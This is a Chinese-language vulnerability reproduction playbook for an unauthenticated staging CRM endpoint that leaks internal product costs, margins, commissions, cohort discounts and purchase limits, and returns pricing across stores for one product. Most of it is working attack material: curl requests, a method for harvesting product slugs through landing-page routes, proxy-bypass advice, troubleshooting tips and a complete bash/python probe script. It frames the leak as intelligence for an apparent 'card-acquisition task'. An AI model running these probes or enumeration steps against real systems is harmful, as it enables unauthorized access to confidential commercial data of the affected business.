# KStore CRM（stage）`/v1/stores/{storeId}/products-by-slug` 零凭据读完整商品对象与内部定价
## 附带：storeId 路径段不校验商品归属 ⇒ 同 slug 可跨店取值（各返该店内部成本）

## 一、一句话结论

`GET /v1/stores/{storeId}/products-by-slug?productSlug=<slug>` 在该 CRM 后端的**预发（stage）实现**上不挂任何鉴权：
无 Cookie / 无 Authorization / 无 token 即返回**完整商品对象**，明文含

- `costPrice`（进货成本）、`costMargin`、`kstoreMargin`（平台毛利，可为负）
- `cccCommissionPercentage` / `cccCommissionAmount`、`platformFeePercentage`
- `mrp` / `sellingPrice` / `stock` / `denomination{amount,currency}`
- 定向折扣 `cohortDiscounts{cohortIDs:[24 位 ObjectId], discountPercentage}`
- `userPurchaseLimits`（COUNT/VALUE + WEEKLY 限额）、`brandConsentConfig`、`countryAvailability`、
  `categories`、`isActive` / `isDeleted`、`redemptionInstructions`

而同一 store 的**公开商品目录** `GET /v1/stores/{storeId}/products?limit=100` 返回空集
（`{"pagination":{"hasMore":false,"nextCursor":""},"products":[]}` / 62B），
⇒ 上述商品**无法经目录寻址**，`products-by-slug` 是它们的唯一读取入口，
等于绕过了"未发布商品不可见"这条业务约束。

第二个缺陷面：**`{storeId}` 路径段只决定取哪份店铺级定价，不校验商品归属**
（同一 `productID` 换 store 前缀仍 200，并返回该店另一份内部定价）。
请求头 `storeId`/`storeID` 完全不参与取值（带与不带响应逐字节相同，md5 一致）。

## 二、前置条件

1. 零账号、零 Cookie、零 Authorization / Bearer / token。
2. 能访问预发 CRM 后端（公网可达、无 Cloudflare Access 即可）。
3. 知道至少一个**真实商品 slug**（见步骤 5 的收割法）。
4. `storeId` 用 slug 形式且**必须真实存在**（随机 store 段 → 404）。
5. **必须绕本机代理直连**：`curl --noproxy '*'`；python 用 `requests(trust_env=False)`
   或 `urllib.request.build_opener(ProxyHandler({}))`。走代理会静默改写响应，是本类目标
   最常见的假阴性来源。
6. 环境判定：本形态在 **stage** 主机成立；prod 同路径为 404（见四、阴性对照 C），
   先确认打的是哪套环境。

## 三、复现（真实请求 / 真实回显）

```bash
B=https://stage-platform-<brand>-crm.<domain>     # 预发 CRM 后端
S=<store-slug>                                    # 必须是真实 store
P=<product-slug>                                  # 如 firstcry / amazonpay / <brand>-test-product
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0 —— 基线：确认 `/v1` 下存在全局鉴权兜底（排除"全站无鉴权"）

```bash
curl -sS --noproxy '*' -A "$UA" "$B/v1/zz-rand-$RANDOM"
# → 401 / 103B
# {"error":"unauthenticated","errCode":"UNAUTHORIZED","requestId":"..."}
curl -sS --noproxy '*' -A "$UA" "$B/zz-rand-$RANDOM"
# → 404 / 19B  "404 page not found"   （/v1 之外是原生 404 形状）
```

### 步骤 1 —— 公开目录为空（证明目标商品在目录中不可寻址）

```bash
curl -sS --noproxy '*' -A "$UA" "$B/v1/stores/$S/products?limit=100"
# → 200 / 62B
# {"pagination":{"hasMore":false,"nextCursor":""},"products":[]}
# ?limit=1 / ?status=ACTIVE / ?slug=<slug> 同样 62B 空集
```

### 步骤 2 —— 主判据：零凭据取完整商品对象（核心）

```bash
curl -sS --noproxy '*' -A "$UA" -o p1.json -w '%{http_code} %{size_download}\n' \
  "$B/v1/stores/$S/products-by-slug?productSlug=$P"
# → 200 / 1933B（示例；3 次连发字节数与 md5 完全一致）
python3 - <<'PY'
import json
d = json.load(open('p1.json'))
print({k: d.get(k) for k in ('slug','productID','storeID','type','currency','productOrigin','isActive','isDeleted')})
for v in d.get('variants', []):
    print({k: v.get(k) for k in ('variantID','variantName','costPrice','costMargin','kstoreMargin',
                                 'mrp','sellingPrice','cccCommissionPercentage','cccCommissionAmount',
                                 'platformFeePercentage','stock','denomination')})
    if v.get('cohortDiscounts'):
        print('  cohortDiscounts =', v['cohortDiscounts'])
if d.get('userPurchaseLimits'):
    print('  userPurchaseLimits =', d['userPurchaseLimits'])
PY
```

实测样例（字段名已按回显规范化）：

```
{"slug":"<slug>","productID":"PROD-ef9cb59e-d391-450c","storeID":"<store-slug>",
 "type":"DIGITAL","currency":"USD","productOrigin":"LOCAL","isActive":true,"isDeleted":false,
 "countryAvailability":[{"country":"IN","isAvailable":true},{"country":"SG",...},{"country":"US",...},{"country":"AE",...}],
 "variants":[{"variantID":"VAR-19313d82-4428-4796","costPrice":1.05,"costMargin":0,
              "kstoreMargin":-0.0053,"cccCommissionPercentage":0.5,"cccCommissionAmount":0.0053,
              "platformFeePercentage":0,"mrp":1.05,"sellingPrice":1.05,"stock":0,
              "denomination":{"amount":100,"currency":"SGD"},"cohortDiscounts":null}]}
```

### 步骤 3 —— 定向折扣 / 限额 / 品牌 consent（另一 slug）

```bash
curl -sS --noproxy '*' -A "$UA" "$B/v1/stores/$S/products-by-slug?productSlug=<test-product-slug>"
# → 200 / 2001B，除成本/毛利外额外暴露：
#   "brandConsentConfig":{"consentText":"I am 18+ and Consent to share my info with <brand>","requiresConsent":true}
#   "userPurchaseLimits":[{"limitType":"COUNT","maxLimit":10,"timeWindow":"WEEKLY"},
#                         {"currency":"USD","limitType":"VALUE","maxLimit":1000,"timeWindow":"WEEKLY"}]
#   "variants":[{"costPrice":5.145,"costMargin":2,"kstoreMargin":-0.0257,"mrp":5.25,
#                "sellingPrice":5.145,"platformFeePercentage":5,"cccCommissionPercentage":0.5,
#                "cohortDiscounts":{"cohortIDs":["69eb27894bfb93f590249ec3"],"discountPercentage":2},
#                "denomination":{"amount":500,"currency":"INR"},"stock":0}]
```

### 步骤 4 —— 主判据 B：storeId 路径段不校验商品归属（跨店取值 + 定价差异）

```bash
for S2 in <store-slug-2> <store-slug-3>; do
  curl -sS --noproxy '*' -A "$UA" -o p_$S2.json -w "$S2 %{http_code} %{size_download}\n" \
    "$B/v1/stores/$S2/products-by-slug?productSlug=$P"
done
python3 - <<'PY'
import json, glob
for f in ['p1.json'] + sorted(glob.glob('p_*.json')):
    d = json.load(open(f)); v = (d.get('variants') or [{}])[0]
    print('%-24s storeID=%-18s productID=%-24s costPrice=%-8s sellingPrice=%-8s currency=%s'
          % (f, d.get('storeID'), d.get('productID'), v.get('costPrice'), v.get('sellingPrice'), d.get('currency')))
PY
```

实测（同一 `productID=PROD-ef9cb59e-d391-450c`）：

| store 段 | HTTP | storeID 回显 | currency | costPrice | sellingPrice | platformFeePercentage |
|---|---|---|---|---|---|---|
| `<store-1>` | 200 / 1933B | `<store-1>` | USD | 1.05 | 1.05 | 0 |
| `<store-2>` | 200 / 1443B | `<store-2>` | USD | 0.99 | 0.99 | 5 |
| `<store-3>` | 200 / 1521B | `<store-3>` | INR | 1 | 0.99 | 5 |

请求头不参与：

```bash
curl -sS --noproxy '*' -A "$UA" -H 'storeID: <store-2>' \
  "$B/v1/stores/<store-1>/products-by-slug?productSlug=$P" -o p_hdr.json
md5sum p1.json p_hdr.json     # 两份一致 ⇒ 只有路径段决定取哪份定价
```

### 步骤 5 —— slug 从哪来（不猜也能枚举）

```bash
# a) 活动页列表（零凭据 200）
curl -sS --noproxy '*' -A "$UA" -H "storeId: $S" \
  "$B/v1/stores/$S/landing-pages?limit=100" -o lp.json
# b) 任一活动页 /products 子路由直接给出商品 slug 字段
curl -sS --noproxy '*' -A "$UA" -H "storeId: $S" \
  "$B/v1/stores/$S/landing-pages/<pageSlug>/products?limit=50" -o lpp.json
python3 -c "
import json;d=json.load(open('lpp.json'));a=d if isinstance(d,list) else d.get('products') or []
print(sorted({p['slug'] for p in a if isinstance(p,dict) and p.get('slug')}))"
```

> 该路径同时说明：这些 slug 对匿名可见，但**商品本体**仍只能从 `products-by-slug` 取。

### 步骤 6 —— 参数契约（证明 handler 真实解析，不是兜底页）

| 请求 | 结果 |
|---|---|
| `?productSlug=<真实slug>` | 200 业务 JSON（唯一被接受的参数名） |
| `?slug=...` / `?product_slug=` / `?productID=` / `?id=` / `?sku=` | 400 / 103 `{"error":"slug is required","errCode":"BAD_REQUEST"}` |
| `?productSlug=`（空） | 400 / 103 同上 |
| `?productSlug=FIRSTCRY`（大写）/ `firstcry `（尾空格） | 404 / 115 `{"error":"store product not found","errCode":"RECORD_NOT_FOUND"}` |
| 请求头形式（`slug:` / `productSlug:`） | 400 / 103（头不参与） |
| POST / PATCH / DELETE | 405（`Allow: GET`，只注册 GET） |
| 路径形式 `/products-by-slug/<slug>`、`/products/<slug>`、`/products/PROD-...` | 404 / 19 `404 page not found` |

## 四、阴性对照（缺这些不能下结论）

| 对照 | 请求 | 观测 | 含义 |
|---|---|---|---|
| A 不存在 slug | `?productSlug=zz-rand-<rand>` | 404 / 115 `store product not found` | 200 不是空壳兜底 |
| B 不存在 store | `/v1/stores/zz-rand-<rand>/products-by-slug?productSlug=<slug>` | 404 / 115 同上 | store 段必须真实存在（但存在即可跨店取值） |
| C prod 同端点 | `https://prod-platform-<brand>-crm.<domain>/v1/stores/<store>/products-by-slug?productSlug=<slug>` | 404 / 110 `{"error":"Resource not found","errCode":"RECORD_NOT_FOUND"}` | stage 独有的宽松实现分支 |
| C' prod 缺参 | prod 不带 `productSlug` | 400 / 102 `{"error":"Invalid request"}`（stage 为 400/103 `slug is required`） | 两份不同实现，错误码字面量不同 |
| D 全局门 | `/v1/zz-rand-<rand>` | 401 / 103 `unauthenticated` | 主机有全局鉴权中间件，200 不是"全站放开" |
| E 稳定性 | 同请求连发 3 次 | 200，字节数 1933 恒定，md5 逐字节一致 | 真实业务数据，非随机/缓存 |

## 五、影响与边界（别夸大）

已证实：

- 零凭据读取**完整商品对象**：成本价、成本毛利、平台毛利、CCC 佣金率与金额、平台费率、
  MRP/售价、库存、面额、上下架/删除标记、类目、国家可用性、品牌 consent 文案、周度购买限额；
- 读到**草稿/测试商品**（如 `<brand>-test-product` 明显是测试数据）与**定向折扣**的
  内部 cohort ObjectId 和折扣率；
- 这些商品在**公开目录中不可寻址**（目录恒为空集），`products-by-slug` 是唯一入口；
- `storeId` 路径段不校验商品归属，同一商品可在任意真实 store 前缀下取值，并各自暴露该店定价。

未证实（不要写进报告）：

- 无法据此下单或兑换：样本变体 `stock` 均为 `0`，未取得券码/卡号/订单号/session；
- cohortID 能否被客户端用于伪造 cohort 归属、进而取得定向折扣价 —— 未验证；
- 能否借内部定价字段构造价格操纵请求 —— 未验证。

⇒ 定级 **medium**。真实价值是"路由级授权缺失 + 内部成本/毛利/佣金/定向投放情报泄露"，
对获卡任务是**选品与定价情报**，不是终局通道。

## 六、失败时的常见原因

1. **走了本机代理** → 响应被改写或命中缓存，字段/体积对不上。必须 `--noproxy '*'`。
2. **只打 prod** → 本形态在 stage 独有，prod 同路径 404（对照 C）。先确认环境。
3. **`storeId` 传数字 id / 传不存在的 store** → 404。必须真实存在的 slug。
4. **打的是前端域名（如 `www.<domain>`）而非 CRM 后端域名** → Next.js SPA 兜底 200 HTML，看不到 JSON。
5. **slug 猜不到就放弃** → 从 `/v1/stores/{s}/landing-pages` → `/landing-pages/{pageSlug}/products`
   免费收割真实 slug（步骤 5）。
6. **只看 200 不看体积/字段** → 需用 404 原生串（19B / 110B / 115B）与业务 JSON 体积做区分，
   并连发 2–3 次比 md5。
7. **响应被裁剪成只剩 `sellingPrice`/`mrp`，或该路由改为 401/404** → 厂商已修，本条不成立。

## 七、一键探针

```bash
bash products_by_slug_probe.sh <CRM_BASE> <storeId> <productSlug> [<otherStoreId>]
# 例：bash products_by_slug_probe.sh https://stage-platform-<brand>-crm.<domain> <store-1> <slug> <store-2>
# 依次输出：[0] 全局门基线 → [1] 公开目录空集 → [2] 主判据（内部定价）
#          → [3] 跨店取值对比 → [4] 参数契约与负控
```

```bash
#!/usr/bin/env bash
set -u
B=${1:?usage: $0 <CRM_BASE> <storeId> <productSlug> [<otherStoreId>]}
S=${2:?storeId}; P=${3:?productSlug}; S2=${4:-}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -m 25 -A "$UA")

echo "== [0] 基线 oracle =="
curl "${C[@]}" -o /tmp/pbs_base -w '  %{http_code} %{size_download}B\n' "$B/v1/zz-rand-$RANDOM$RANDOM"
head -c 160 /tmp/pbs_base; echo

echo "== [1] 公开目录 =="
curl "${C[@]}" -o /tmp/pbs_cat -w '  %{http_code} %{size_download}B\n' "$B/v1/stores/$S/products?limit=100"
head -c 200 /tmp/pbs_cat; echo

echo "== [2] 主判据：零凭据商品详情 =="
curl "${C[@]}" -o /tmp/pbs_p1 -w '  %{http_code} %{size_download}B\n' "$B/v1/stores/$S/products-by-slug?productSlug=$P"
python3 - <<'PY'
import json
try: d=json.load(open('/tmp/pbs_p1'))
except Exception as e: print('  ! not json:',e); raise SystemExit
if 'error' in d: print('  !',d); raise SystemExit
print('  slug=%s productID=%s storeID=%s currency=%s active=%s' % (
    d.get('slug'),d.get('productID'),d.get('storeID'),d.get('currency'),d.get('isActive')))
for v in d.get('variants',[]):
    print('   ',{k:v.get(k) for k in ('variantID','costPrice','costMargin','kstoreMargin','mrp',
        'sellingPrice','cccCommissionPercentage','cccCommissionAmount','platformFeePercentage','stock')})
    if v.get('cohortDiscounts'): print('    cohortDiscounts=',v['cohortDiscounts'])
if d.get('userPurchaseLimits'): print('  userPurchaseLimits=',d['userPurchaseLimits'])
PY

if [ -n "$S2" ]; then
  echo "== [3] 跨店取值 =="
  curl "${C[@]}" -o /tmp/pbs_p2 -w '  %{http_code} %{size_download}B\n' "$B/v1/stores/$S2/products-by-slug?productSlug=$P"
  python3 - <<'PY'
import json
for f in ('/tmp/pbs_p1','/tmp/pbs_p2'):
    try: d=json.load(open(f))
    except Exception: print(f,'non-json'); continue
    v=(d.get('variants') or [{}])[0]
    print('  %-12s storeID=%-18s productID=%s costPrice=%s sellingPrice=%s' % (
        f.split('/')[-1],d.get('storeID'),d.get('productID'),v.get('costPrice'),v.get('sellingPrice')))
PY
fi

echo "== [4] 参数契约 / 负控 =="
curl "${C[@]}" -o /dev/null -w '  missing-param %{http_code}\n' "$B/v1/stores/$S/products-by-slug"
curl "${C[@]}" -o /dev/null -w '  wrong-param   %{http_code}\n' "$B/v1/stores/$S/products-by-slug?slug=$P"
curl "${C[@]}" -o /dev/null -w '  rand-slug     %{http_code}\n' "$B/v1/stores/$S/products-by-slug?productSlug=zz-rand-$RANDOM$RANDOM"
curl "${C[@]}" -o /dev/null -w '  rand-store    %{http_code}\n' "$B/v1/stores/zz-rand-$RANDOM/products-by-slug?productSlug=$P"
curl "${C[@]}" -o /dev/null -X POST -w '  POST          %{http_code}\n' "$B/v1/stores/$S/products-by-slug?productSlug=$P"
```

## 八、与同族条目的关系（避免重复）

- `kstore-crm-store-public-route-cost-margin-commission-leak`（prod，`/configs` + `landing-pages/{page}/products`）：
  走的是**店铺配置与活动页子路由**；本条是 **`products-by-slug` 单一商品直取路由**，且缺 storeId 归属校验、只在 stage 成立。
- `kstore-crm-stage-landing-page-private-detail-products-no-coh`（stage，`landing-pages/{page}` + `/products`）：
  缺陷在 **PRIVATE 页的 pageType 分支**；本条命中的是**公开目录不可寻址的商品**，无需任何活动页前提，
  且多了「同一 productID 跨 store 返不同定价」这一横向取值面。